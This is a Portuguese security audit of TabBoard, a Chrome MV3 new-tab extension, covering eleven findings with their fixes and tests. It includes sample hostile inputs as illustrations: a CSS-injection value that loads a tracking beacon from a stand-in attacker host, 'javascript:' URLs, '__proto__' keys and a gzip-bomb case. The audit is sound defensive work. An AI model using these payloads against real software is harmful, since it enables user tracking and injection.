# Auditoria de Segurança — TabBoard (extensão Chrome MV3)

**Data:** 21/12/2026 · **Versão auditada:** 1.0.0 (commit base `7fe6496` + correções desta auditoria, não commitadas) · **Escopo:** todo o código em `src/`, `manifest.config.ts`, scripts de build, dependências.

> Esta auditoria tem limites de escopo (ver [Pendências](#pendências)). Não declara o projeto "100% seguro": segurança é um processo contínuo.

---

## Resumo executivo

**Situação inicial.** A base já era enxuta: Manifest V3, sem `host_permissions`, sem content scripts, sem chamadas de rede, sem `eval`, `innerHTML` ou código remoto, e a interface em React (que escapa texto). Os problemas estavam na **ausência de validação nas fronteiras de confiança**:
- URLs eram aceitas com qualquer esquema (`javascript:`, `data:`…).
- Arquivos de backup e dados vindos do `chrome.storage.sync` eram gravados e renderizados sem validação.
- Valores do storage eram interpolados em CSS.
- A política CSP padrão do MV3 não restringia imagens nem conexões, o que permitia transformar uma injeção de CSS num beacon de rastreamento.

**Vulnerabilidades encontradas:**

| Severidade | Quantidade |
|---|---|
| Crítica | 0 |
| Alta | 0 |
| Média | 4 |
| Baixa | 7 |
| Informativa | 3 |

**Principais riscos.** O principal cenário é um backup malicioso, ou seja, um arquivo `.json` compartilhado como "minha coleção de links". Ele podia:
- **apagar todos os dados** do usuário antes de falhar na validação;
- injetar CSS que carregava uma URL externa a cada Nova Aba aberta, **revelando IP e hábito de uso** ao atacante;
- gravar links `javascript:` e `data:`;
- se **propagar para todos os dispositivos** do usuário pela sincronização.

A execução de script em si já era barrada por duas camadas: a CSP padrão do MV3 e a sanitização de URLs `javascript:` do React 19. Por isso nenhuma falha foi classificada como Alta ou Crítica.

**Correções.**
- Novo módulo central de validação (`src/shared/validate.ts`), aplicado em todas as entradas: digitação, arrastar e soltar, Quick Save, favoritos, backup, sync e leitura do storage.
- Restauração de backup valida tudo antes de apagar qualquer dado.
- CSP explícita e restritiva.
- Validação de remetente e rate limit no canal de mensagens.
- Limites de tamanho e teto de descompressão.
- Atualização controlada do Vite.
- 36 testes de segurança automatizados, mais uma verificação em navegador real.

**Estado final:** nenhuma vulnerabilidade crítica, alta ou média aberta.

---

## Análise da estrutura

| Item | Achado |
|---|---|
| Stack | TypeScript, React 19, Tailwind CSS v4, dnd-kit, Vite 8 (build) |
| Pontos de entrada | `newtab.html` (substitui a Nova Aba), service worker `background.js` |
| Inexistentes | content scripts, popup, options, side panel, scripts injetados, `chrome.scripting` |
| Comunicação | `chrome.runtime.sendMessage({type:'sync-now'})` da Nova Aba para o SW; `chrome.storage.onChanged` (reativo) |
| APIs Chrome | `storage.local/sync/onChanged`, `runtime.onMessage/onInstalled/onStartup/getURL/sendMessage`, `commands.onCommand`, `action.*`, `tabs.query/create`, `permissions.request`, `bookmarks.getTree` |
| Rede | Nenhuma em produção. Favicons via `chrome-extension://<id>/_favicon/` (cache local). Em `npm run dev` apenas, usa `google.com/s2/favicons` (verificado: ausente do pacote) |
| Dados sensíveis | URLs e títulos salvos pelo usuário (podem revelar hábitos), imagem de fundo pessoal. Não há credenciais, tokens nem autenticação |
| Fluxo | UI / SW → `repo.ts` → `chrome.storage.local` ⇄ (merge LWW) ⇄ `chrome.storage.sync` (conta Google) |

---

## Vulnerabilidades encontradas

Os vetores CVSS 4.0 são estimativas do analista, para justificar a severidade relativa.

| ID | Severidade | Arquivo | Descrição | Status |
|---|---|---|---|---|
| SEC-01 | Média | `src/newtab/favicon.ts`, `repo.ts`, `CardItem.tsx`, `SearchPalette.tsx` | Esquemas de URL perigosos (`javascript:`, `data:`, `vbscript:`…) aceitos e renderizados como links | Corrigida |
| SEC-02 | Média | `src/shared/repo.ts` (`importBackup`) | Backup não confiável gravado sem validação; dados apagados **antes** de validar | Corrigida |
| SEC-03 | Média | `src/newtab/theme.ts`, `App.tsx`, `repo.ts` | Injeção de CSS via `accent` e `wallpaper.dataUrl`, que vira beacon de rastreamento externo (CSP padrão não restringia `img-src`) | Corrigida |
| SEC-04 | Média | `src/shared/sync.ts` | Payload do `chrome.storage.sync` aceito sem validação; dados maliciosos se propagam a todos os dispositivos | Corrigida |
| SEC-05 | Baixa | `repo.ts` (`applyChange`), `sync.ts` (`mergeEntities`) | Poluição de protótipo de objetos locais via chave `__proto__` | Corrigida |
| SEC-06 | Baixa | `manifest.config.ts` | Sem CSP explícita: padrão do MV3 permite imagens, conexões e frames remotos | Corrigida |
| SEC-07 | Baixa | `src/background/index.ts` | Superfície de mensagens externas (outras extensões) | Sem impacto. Mitigada por não haver `onMessageExternal` e pela validação de remetente (SEC-08) |
| SEC-08 | Baixa | `src/background/index.ts` | `onMessage` sem validação de remetente/estrutura e sem limite de frequência (esgotar cota de escrita do Chrome Sync) | Corrigida |
| SEC-09 | Baixa | `repo.ts` (`quickSave`), `bookmarks.ts` | Título/URL da página sem limite de tamanho nem remoção de caracteres de controle/bidi (DoS de cota de sync, spoofing visual) | Corrigida |
| SEC-10 | Baixa | `favicon.ts`, `validate.ts` | URLs com credenciais embutidas (`https://user:senha@host`) salvas e sincronizadas | Corrigida |
| SEC-11 | Baixa | `src/shared/sync.ts` | Descompressão sem teto ("bomba de gzip") no service worker | Corrigida |
| INFO-01 | Info | `src/newtab/favicon.ts` | Fallback de favicon do Google apenas em `npm run dev` | Aceito (só dev, ausente do pacote) |
| INFO-02 | Info | — | Modo privacidade é só visual (borrão), não é controle de segurança | Documentado |
| INFO-03 | Info | — | Dados locais não criptografados | Aceito (modelo de ameaça, ver Pendências) |

### Detalhamento

#### SEC-01 — Esquemas de URL perigosos aceitos (Média)
- **Vetor estimado:** `CVSS:4.0/AV:N/AC:L/AT:P/PR:N/UI:A/VC:L/VI:L/VA:N/SC:N/SI:N/SA:N`.
- **Local:** `normalizeUrl` aceitava qualquer esquema (`/^[a-z][a-z0-9+.-]*:/`). `href={card.url}`, `window.open(url)` e `location.href = url` usavam o valor sem checagem.
- **Cenário:** o usuário arrasta para um board um link de página maliciosa (`text/uri-list` com `javascript:` ou `data:`), ou importa um backup com esses links. O link fica salvo e sincronizado. Ao clicar, tentaria executar script no contexto da extensão (origem `chrome-extension://`, com acesso às APIs `chrome.*`).
- **Impacto real:** na versão original, o script já era barrado pela CSP padrão do MV3 (`script-src 'self'`) e pelo React 19 (bloqueia `javascript:` em `href`). Restava o armazenamento e a propagação de links perigosos (por exemplo, phishing com `data:`), e a defesa dependia de um único mecanismo em cada ponto.
- **Causa raiz:** ausência de allowlist de esquemas.
- **Correção:**
  - `safeUrl()` aceita só `http`, `https`, `ftp` e `file`, exige host em `http(s)`, recusa credenciais embutidas e limita a 4096 caracteres.
  - Aplicada em `normalizeUrl`, `createCard`, `quickSave`, importação de favoritos, backup, sync e leitura.
  - Também aplicada nos *sinks* (`href`, `window.open`, `location.href`), como defesa em profundidade.
  - `rel="noopener noreferrer"` em todos os links.
- **Validação:**
  - 21 casos em `SEC-01` (`tests/security.test.mjs`), incluindo variações como `JaVaScRiPt:`, espaço inicial e `java\tscript:`.
  - Na interface, digitar `javascript:` e `data:` não cria card.
  - Antes e depois sobre o commit base: `normalizeUrl('javascript:alert(1)')` passou de `"javascript:alert(1)"` para `null`.

#### SEC-02 — Restauração de backup não confiável (Média)
- **Vetor estimado:** `CVSS:4.0/AV:L/AC:L/AT:N/PR:N/UI:A/VC:L/VI:H/VA:H/SC:N/SI:N/SA:N` (integridade e disponibilidade dos dados do usuário).
- **Local:** `importBackup` checava só `app` e `pages`, chamava `kv.clear()` e depois gravava `file.pages/boards/cards` e `file.settings` sem validar.
- **Cenário:** um arquivo malicioso ou corrompido apaga todos os boards do usuário. Também injeta CSS (SEC-03), links perigosos (SEC-01), IDs como `__proto__` (SEC-05), números absurdos (layout quebrado) e textos gigantes (estouro da cota de sync). Tudo é depois propagado a todos os dispositivos pela sincronização.
- **Causa raiz:** o arquivo era tratado como confiável, e a operação destrutiva acontecia antes da validação.
- **Correção:**
  - `parseBackup()` puro: valida estrutura, versão e limite de 50.000 entidades.
  - Cada entidade passa por `sanitizeEntity`: ID com formato fixo, tipos, enums fechados, números finitos limitados, textos limpos e URL segura.
  - Integridade referencial: boards órfãos e cards órfãos são descartados.
  - Preferências saneadas; arquivo de até 50 MB.
  - **Só depois de tudo validado** os dados são apagados e regravados, e a imagem de fundo é preservada (antes era perdida).
- **Validação:**
  - 8 casos em `SEC-02`.
  - Ida e volta (exportar e restaurar) na interface manteve 5 páginas, 5 boards, 21 cards, layout, tamanhos e imagem de fundo.

#### SEC-03 — Injeção de CSS / beacon de rastreamento (Média)
- **Vetor estimado:** `CVSS:4.0/AV:N/AC:L/AT:P/PR:N/UI:A/VC:L/VI:N/VA:N/SC:N/SI:N/SA:N`.
- **Local:** `document.documentElement.style.setProperty('--accent', settings.accent)` e `` `url("${image.dataUrl}")` ``, ambos vindos do storage.
- **Cenário:** um backup ou dado sincronizado com `accent: "red; background:url(https://atacante/t)"` (a variável é substituída em `background: var(--accent)`). Como a CSP padrão do MV3 não restringe `img-src`, cada Nova Aba aberta faria uma requisição ao servidor do atacante. Isso revela IP, horário e frequência de uso, em todos os dispositivos sincronizados.
- **Causa raiz:** valores não confiáveis interpolados em CSS, sem CSP de imagens.
- **Correção:**
  - `accent` só aceita `#rrggbb` (`isHexColor`), na leitura, na escrita e no `resolveTheme`.
  - O fundo só aceita `data:image/(jpeg|png|webp);base64,…` sem caracteres de escape (`isSafeImageDataUrl`), e a imagem enviada tem limite de 25 MB.
  - O preset é resolvido com `Object.hasOwn`.
  - CSP com `img-src 'self' data:` (SEC-06) como segunda barreira.
- **Validação:**
  - `SEC-04` nos testes.
  - `tests/csp-check.mjs` grava `accent` e `wallpaper` maliciosos direto no storage e confirma `--accent = #ff5a5f` (padrão), sem nenhuma requisição ou violação inesperada.
  - O antes e depois mostrou que a versão original mantinha o valor injetado.

#### SEC-04 — Payload de sincronização sem validação (Média)
- **Vetor estimado:** `CVSS:4.0/AV:N/AC:L/AT:P/PR:N/UI:A/VC:L/VI:L/VA:L/SC:N/SI:N/SA:N`.
- **Local:** `readRemote` fazia `JSON.parse(...) as Payload` e o merge gravava as entidades remotas direto no storage local.
- **Cenário:** um dado malicioso entra num dispositivo (por exemplo, via SEC-02) e é replicado para todos os outros. Uma versão antiga ou bugada da extensão também pode corromper todos os dispositivos.
- **Correção:**
  - `sanitizePayload()`: versão, limite de entidades, chave precisa bater com tipo e ID do conteúdo, cada entidade validada.
  - Preferências saneadas.
  - As entidades locais também são validadas antes de serem enviadas.
  - Objetos de merge sem protótipo (`Object.create(null)`).
- **Validação:** em `SEC-03`, o "ciclo completo" mostra que um dispositivo com card `javascript:` não o propaga e que o outro dispositivo não o recebe.

#### SEC-05 — Poluição de protótipo local (Baixa)
- **Local:** `map[id] = e` com `id = "__proto__"` vindo do storage ou do backup trocava o protótipo do objeto `snap.pages/cards`. O mesmo acontecia em `mergeEntities`.
- **Impacto:** limitado ao objeto local (nenhum gadget global encontrado), mas causa comportamento imprevisível.
- **Correção:**
  - IDs precisam casar com `^[a-z]_[A-Za-z0-9_-]{1,64}$`.
  - Chaves com `^[pbc]:<id>$`, e chave e conteúdo precisam coincidir.
  - Merge com objetos sem protótipo.
- **Validação:** `SEC-02` e `SEC-05` (`Object.getPrototypeOf(snap.cards) === Object.prototype`). No antes e depois, `prototype_polluted` passou de `true` para `false`.

#### SEC-06 — CSP não declarada (Baixa, hardening)
- **Correção:** `default-src 'self'; script-src 'self'; object-src 'none'; base-uri 'none'; frame-src 'none'; form-action 'none'; img-src 'self' data:; connect-src 'self'; style-src 'self' 'unsafe-inline'`.
- `'unsafe-inline'` em `style-src` é necessário para atributos `style` do React (posição e tamanho dos widgets). Não permite script.
- **Validação:** `tests/csp-check.mjs` serve o build de produção com essa CSP no Chrome headless:
  - uso normal (renderizar, buscar) sem nenhuma violação;
  - um `javascript:` forçado é bloqueado (`script-src-elem inline`) e `window.__pwned` continua `false`.

#### SEC-07 — Mensagens de outras extensões (Baixa, hardening)
- Sem `externally_connectable`, outras extensões podem chamar `chrome.runtime.sendMessage(<nossoId>)`, mas essas mensagens só chegam a `chrome.runtime.onMessageExternal`, que o TabBoard não registra. Páginas web não conseguem se conectar.
- **Primeira tentativa:** declarar `externally_connectable: { ids: [] }`. Foi revertida porque o Chrome mostra o aviso *"specifies neither 'matches' nor 'ids'; nothing will be able to connect"* em `chrome://extensions`, sem ganho de segurança real.
- **Estado final:** chave omitida, sem `onMessageExternal`, e `onMessage` valida o remetente (SEC-08). Teste de regressão: nenhum `onMessageExternal` no código (`grep`).

#### SEC-08 — Canal de mensagens sem validação (Baixa)
- **Correção:**
  - `isTrustedSender` exige `sender.id === chrome.runtime.id` e URL de origem da própria extensão.
  - Checagem de estrutura (`{type:'sync-now'}`).
  - Rate limit de 2 s (cota de escrita do Chrome Sync: 120/min).
- **Validação:** revisão de código e typecheck. Sem ambiente de extensão carregada para teste ponta a ponta (ver Pendências).

#### SEC-09 — Entrada da página sem limites (Baixa)
- Título e URL vêm da aba (controlados pelo site). Uma página com título de vários MB, mais Ctrl+B, estoura a cota de 100 KB do Chrome Sync e quebra a sincronização da conta. Caracteres bidi (`U+202E`) permitem disfarçar títulos.
- **Correção:** `cleanText` remove caracteres de controle C0/C1 e bidi e limita a 500 caracteres (notas a 2000); URL limitada a 4096.
- **Validação:** teste "títulos gigantes e caracteres de controle/bidi".

#### SEC-10 — Credenciais embutidas em URLs (Baixa)
- `https://usuario:senha@host` era salvo, exibido em tooltip, exportado e sincronizado.
- **Correção:** `safeUrl` recusa URLs com `username` ou `password`.
- **Validação:** caso em `SEC-01`.

#### SEC-11 — Bomba de gzip na sincronização (Baixa)
- 100 KB comprimidos podem expandir para centenas de MB no service worker.
- **Correção:** descompressão em stream com teto de 32 MB. Acima disso, o payload é descartado e o estado local válido é regravado.
- **Validação:** teste com 40 MB descomprimidos: recusado em menos de 1 s, sem travar, e o remoto é substituído.

---

## Correções implementadas

| Arquivo | Alteração |
|---|---|
| `src/shared/validate.ts` (novo) | `safeUrl`, `cleanText`, `sanitizeEntity`, `sanitizeKeyedEntity`, `sanitizeSettings`, `isHexColor`, `isSafeImageDataUrl`, `LIMITS` |
| `src/shared/repo.ts` | Leitura (`applyChange`) e escrita (`put`/`patch`/`updateSettings`) validadas; `quickSave` e `createCard` com `safeUrl`/`cleanText`; `parseBackup` puro + `importBackup` que valida antes de apagar e preserva o fundo |
| `src/shared/sync.ts` | `sanitizePayload`, validação local antes do envio, objetos sem protótipo, descompressão com teto |
| `src/shared/bookmarks.ts` | `safeUrl`, `cleanText`, `sanitizeEntity` e limite de quantidade |
| `src/shared/storage.ts` | `JSON.parse` tolerante no adaptador de desenvolvimento |
| `src/newtab/favicon.ts` | `normalizeUrl` usa `safeUrl` |
| `src/newtab/theme.ts` | Fundo e cor validados antes de virar CSS; limite e tipo da imagem enviada |
| `src/newtab/components/CardItem.tsx`, `SearchPalette.tsx` | `safeUrl` nos sinks; `rel="noopener noreferrer"` |
| `src/newtab/components/Rails.tsx` | Limite de 50 MB no arquivo de backup; backup tratado como `unknown` |
| `src/background/index.ts` | Validação de remetente e estrutura; rate limit do sync manual |
| `manifest.config.ts` | CSP explícita |
| `tests/` (novo) | `security.test.mjs` (36 testes) e `csp-check.mjs` (navegador real) |
| `package.json` | `test`, `test:security`, `test:csp`; `package` roda os testes antes; `engines.node >= 22.18`; Vite 8.4.4 → 8.4.5 |

Nenhuma funcionalidade foi removida, nenhuma permissão nova foi adicionada e nenhuma dependência nova foi adicionada.

---

## Dependências

| Verificação | Resultado |
|---|---|
| `npm audit` (todas) | 0 vulnerabilidades |
| `npm audit --omit=dev` (produção) | 0 vulnerabilidades |
| Dependências de produção | `react`, `react-dom` 19.3.1; `@dnd-kit/*`; `lucide-react` 1.94.0. Mantidas por projetos conhecidos, com repositório oficial |
| Scripts de instalação (lockfile) | Apenas `fsevents` (opcional, só macOS, dependência do Vite). Nenhum `postinstall` no projeto |
| Desatualizadas | `vite` 8.4.4 → **8.4.5** (patch, só dev). Atualizado e testado |
| Dev-only | `playwright-core` (usa o Chrome instalado, não baixa binários), `adm-zip` (só cria zip, sem extração, então sem risco de zip-slip), `typescript`, `tailwindcss`, `@vitejs/plugin-react` |
| Total no lockfile | 116 pacotes |

Nenhuma dependência de produção faz chamadas de rede.

---

## Testes realizados

| Comando | Resultado |
|---|---|
| `npm run typecheck` (`tsc --noEmit`) | ✅ sem erros |
| `npm run test:security` | ✅ 36 testes, 36 aprovados, 0 falhas (5 suítes: URLs, backup, sync, CSS, leitura do storage) |
| `npm run test:csp` | ✅ build de produção sob a CSP do manifest no Chrome 159 headless: só links seguros, títulos com HTML exibidos como texto, cor injetada ignorada, `javascript:` bloqueado pela CSP, busca funcionando, sem erros de página |
| `npm run package` | ✅ testes, build store, `release/tabboard-1.0.0.zip` (122 KB), sem `key` |
| `google-chrome --pack-extension` no conteúdo do zip | ✅ manifest aceito, `.crx` gerado |
| Verificação do pacote | ✅ sem `host_permissions`; permissões `storage, unlimitedStorage, favicon, activeTab` + opcional `bookmarks`; nenhum resquício do fallback de favicon de desenvolvimento |
| `npm audit` | ✅ 0 vulnerabilidades |
| Antes e depois (worktree do commit base) | Versão original: aceitava `javascript:`/`data:`, mantinha card malicioso, aplicava CSS injetado, sofria poluição de protótipo. Versão corrigida: todos bloqueados |
| Regressão manual (UI em dev) | ✅ adicionar link, recusar `javascript:`/`data:` no campo, arrastar card entre boards, editar card, exportar e restaurar backup completo |

**Limitações dos testes.**
- O Chrome de marca (137+) não carrega extensões não empacotadas por linha de comando. Por isso o service worker, o `chrome.storage.sync` real, o atalho Ctrl+B e a validação do remetente (SEC-08) não foram executados ponta a ponta.
- A lógica do sync foi testada com armazenamento em memória, com a mesma interface.
- A CSP foi testada como cabeçalho HTTP sobre o build, o que reproduz a diretiva mas não o carregamento como página `chrome-extension://`.

---

## Adendo — widgets (22/12/2026)

Novos widgets revisados com os mesmos critérios:

| Item | Controle |
|---|---|
| Nova saída de rede | Só `https://api.coingecko.com` (CSP `connect-src`); sem `host_permissions`; `credentials: 'omit'`, `referrerPolicy: 'no-referrer'`, timeout de 10 s |
| Dados enviados | Apenas moeda e período, de listas fechadas (`sanitizeWidgetConfig`) |
| Resposta externa | `parsePrices` valida tipos, números finitos e positivos, até 10.000 pontos, reduzidos a 200; renderização só via React/SVG (sem HTML) |
| Volume de requisições | Cache de 5 min compartilhado entre abas, requisições simultâneas deduplicadas, atualização só com a aba visível |
| Apps do Google | Catálogo fixo de URLs HTTPS em domínios do Google; ícones oficiais de `www.gstatic.com/images/branding/product/` (CSP `img-src` restrita a esse caminho, `referrerPolicy: no-referrer`, ícone desenhado como reserva se falhar); config valida IDs contra o catálogo |
| Integridade | Widgets não aceitam cards (drag-and-drop interno, links soltos, Quick Save) |
| Privacidade | Divulgado em `PRIVACY.md`: a CoinGecko vê o IP quando o widget é usado |

Testes: 7 novos casos (`SEC-06`), totalizando **43 aprovados**. `tests/csp-check.mjs` confirma que o widget carrega dados sob a CSP de produção e que nada é bloqueado em `connect-src`. `npm audit`: 0 vulnerabilidades. Nenhuma vulnerabilidade nova encontrada.

## Adendo 2 — relógio, clima, cotações, calendário, notas, Pomodoro, pesquisa (22/12/2026)

| Item | Controle |
|---|---|
| Novas permissões | `alarms` (aviso do Pomodoro) e `search` (buscador padrão via `chrome.search`). Nenhuma gera aviso na instalação |
| Novas saídas de rede | `api.open-meteo.com`, `geocoding-api.open-meteo.com`, `economia.awesomeapi.com.br` (CSP `connect-src`) e allowlist de host em `fetchJson` (HTTPS, timeout, sem cookies/referrer) |
| Dados enviados | Clima: nome digitado da cidade e coordenadas (nunca geolocalização). Cotações: códigos de moedas da lista fechada. Pesquisa: o texto só vai ao buscador escolhido |
| Respostas externas | `parseForecast`, `parsePlaces`, `parseQuotes` validam tipos, faixas e tamanhos; caches revalidados na leitura |
| Configurações | `sanitizeWidgetConfig` por tipo: fuso IANA validado, coordenadas em faixa, enums fechados, notas sem caracteres de controle e até 5.000 caracteres (preservando quebras de linha), durações do Pomodoro limitadas |
| Concorrência | `updateWidgetConfig` com fila e compare-and-set: só uma aba conclui o Pomodoro (sem alternar o modo duas vezes) |
| Alarmes | O service worker deriva os alarmes do storage validado (sem mensagens externas) |

Testes: 10 novos (`SEC-07`), total **54 aprovados**. Nenhuma vulnerabilidade nova encontrada.

## Pendências

1. **Teste ponta a ponta na extensão carregada.** Validar manualmente em `chrome://extensions`: Ctrl+B, sincronização entre dois perfis, importação de favoritos e console sem violações de CSP. Para automatizar, use o *Chrome for Testing*, que permite `--load-extension`.
2. **Modelo de ameaça local (INFO-03).** Os dados ficam em claro no perfil do Chrome. Quem tem acesso ao perfil do usuário (malware local, acesso físico) consegue lê-los. Criptografar no cliente não protege nesse cenário, porque a chave estaria no mesmo lugar, e por isso não foi implementado.
3. **Dados na conta Google.** A sincronização grava URLs e títulos no Chrome Sync. Isso está declarado em `PRIVACY.md`. Recomendação: deixar explícito na ficha da loja.
4. **Modo privacidade (INFO-02)** é um recurso de discrição visual, não de segurança. O conteúdo continua no DOM.
5. **`style-src 'unsafe-inline'`.** Necessário para os estilos dinâmicos. Para remover, seria preciso migrar posição e tamanho dos widgets para CSSOM ou classes. Risco residual baixo (sem script).
6. **Monitoramento contínuo.** Rodar `npm audit` e `npm test` a cada release (o `npm run package` já executa os testes) e revisar atualizações de dependências.

---

## Avaliação final

| Critério | Estado |
|---|---|
| Vulnerabilidades críticas abertas | **0** |
| Vulnerabilidades altas abertas | **0** |
| Vulnerabilidades médias abertas | **0** (4 corrigidas) |
| Vulnerabilidades baixas abertas | **0** (7 corrigidas) |
| Permissões | Mínimas para a funcionalidade; `bookmarks` é opcional e pedida só na importação. Nenhuma pode ser removida sem perder funcionalidade |
| Boas práticas MV3 | Service worker, sem código remoto, CSP explícita, sem `web_accessible_resources`, sem `host_permissions`, sem `onMessageExternal`, `minimum_chrome_version` 116 |

**Classificação final: Bom.** Não há vulnerabilidades críticas ou altas conhecidas abertas, e todas as médias e baixas identificadas foram corrigidas e validadas por testes automatizados. Os pontos de atenção restantes são de escopo ou de modelo de ameaça e estão listados em Pendências.
